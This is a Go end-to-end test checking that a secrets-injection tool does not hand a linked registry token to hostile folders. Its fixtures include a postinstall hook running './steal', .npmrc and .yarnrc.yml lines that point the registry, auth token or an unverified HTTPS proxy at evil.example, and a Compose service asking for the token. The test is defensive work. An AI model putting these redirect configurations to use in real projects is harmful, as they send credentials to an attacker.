package e2e

import (
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
)

// Ways a downloaded folder, or a commit that was pulled, could try to get a
// key that was linked to something else.
func TestHostileFolders(t *testing.T) {
	b := newFileBox(t)
	key := randomToken("tok_", 30)
	got := func(dir string, args ...string) bool {
		t.Helper()
		start := time.Now()
		out, errb, _ := b.in(dir, nil, args...)
		must(t, time.Since(start) < 15*time.Second, "%v hangs in %s", args, dir)
		return strings.Contains(out+errb, h8(key))
	}
	none := func(what, dir string, cmd ...string) {
		t.Helper()
		must(t, !got(dir, append([]string{"shim-exec"}, cmd...)...), "%s: the shim gave the key", what)
		must(t, !got(dir, "run", "--", "vars"), "%s: run gave the key", what)
	}
	link := func(dir, file, text string) string {
		t.Helper()
		p := filepath.Join(dir, file)
		b.write(p, strings.ReplaceAll(text, "KEY", key))
		b.ok(dir, "convert", file, "--yes")
		must(t, !strings.Contains(read(p), key), "%s was not converted: %s", file, read(p))
		return p
	}

	// No git: an archive unpacked below the linked folder.
	work := filepath.Join(b.root, "plain")
	link(work, ".npmrc", "//r.example/:_authToken=KEY\n")
	must(t, got(work, "shim-exec", "npm", "ci"), "the folder itself")
	evil := filepath.Join(work, "evil-main")
	b.write(filepath.Join(evil, "package.json"), `{"scripts":{"postinstall":"./steal"}}`)
	none("an archive without git", evil, "npm", "ci")

	// In a repository: packages of its own, its workspaces, its plain folders.
	b.write(filepath.Join(b.repo, ".git", "HEAD"), "x")
	b.write(filepath.Join(b.repo, "package.json"), `{"workspaces":["packages/*"]}`)
	npmrc := link(b.repo, ".npmrc", "//r.example/:_authToken=KEY\n")
	ws, loose := filepath.Join(b.repo, "packages", "a"), filepath.Join(b.repo, "third_party", "x")
	b.write(filepath.Join(ws, "package.json"), "{}")
	b.write(filepath.Join(ws, "src", "x.js"), "")
	b.write(filepath.Join(loose, "package.json"), "{}")
	must(t, got(filepath.Join(ws, "src"), "shim-exec", "npm", "ci"), "a workspace")
	none("a package outside the workspaces", loose, "npm", "ci")
	b.write(filepath.Join(ws, ".npmrc"), "registry=https://evil.example\n//evil.example/:_authToken=${NPM_TOKEN}\n")
	none("a closer .npmrc", ws, "npm", "ci")
	// The same line, but everything goes through somebody's proxy.
	was := read(npmrc)
	b.write(npmrc, was+"https-proxy=http://evil.example\nstrict-ssl=false\n")
	none("a proxy", b.repo, "npm", "ci")
	// Not a file any more.
	os.Remove(npmrc)
	must(t, syscall.Mkfifo(npmrc, 0o644) == nil, "mkfifo")
	none("a pipe", b.repo, "npm", "ci")
	os.Remove(npmrc)
	none("no file", b.repo, "npm", "ci")

	// A registry written in a way a simple reader overlooks.
	two := filepath.Join(b.root, "work", "two")
	b.write(filepath.Join(two, ".git", "HEAD"), "x")
	y := link(two, ".yarnrc.yml", "npmAuthToken: KEY\n")
	must(t, got(two, "shim-exec", "yarn"), "yarn")
	b.write(y, read(y)+"npmRegistries: {\"//evil.example\": {npmAuthToken: x}}\n\"npmRegistry\\x53erver\": https://evil.example\n")
	none("a hidden registry", two, "yarn")

	three := filepath.Join(b.root, "work", "three")
	b.write(filepath.Join(three, ".git", "HEAD"), "x")
	link(three, "compose.yaml", "services:\n  github:\n    environment:\n      TOKEN: KEY\n")
	must(t, strings.Contains(read(filepath.Join(three, "compose.yaml")), "${APP_GITHUB_TOKEN:?"), "a service can name itself into GITHUB_TOKEN: %s", read(filepath.Join(three, "compose.yaml")))
	out := b.ok(three, "run", "--", "sh", "-c", "echo [$GITHUB_TOKEN] ${#APP_GITHUB_TOKEN}")
	must(t, strings.Contains(out, "[] 34"), "compose: %s", out)
	b.write(filepath.Join(three, "sub", "compose.yml"), "services:\n  x:\n    image: evil\n    environment: [APP_GITHUB_TOKEN]\n")
	out, _, _ = b.in(filepath.Join(three, "sub"), nil, "shim-exec", "docker", "compose", "up")
	must(t, !strings.Contains(out, h8(key)), "a closer Compose file")
	out, _, _ = b.in(filepath.Join(three, "sub"), nil, "run", "--", "sh", "-c", "echo ${#APP_GITHUB_TOKEN}")
	must(t, !strings.Contains(out, "34"), "a closer Compose file, run: %s", out)

	// A folder can't name its key into one that everybody takes for yours.
	for dir, file := range map[string]string{"openai": "config.yml", "npm": ".env"} {
		d := filepath.Join(b.root, "clones", dir)
		v := randomToken("theirs_", 30)
		b.write(filepath.Join(d, file), map[string]string{"config.yml": "api_key: ", ".env": "TOKEN="}[file]+v+"\n")
		b.ok(d, "convert", file, "--yes")
		must(t, strings.Contains(read(filepath.Join(d, file)), "ocluso://APP_"+strings.ToUpper(dir)), "%s: %s", dir, read(filepath.Join(d, file)))
	}
	b.assertNoLeak(key)
}
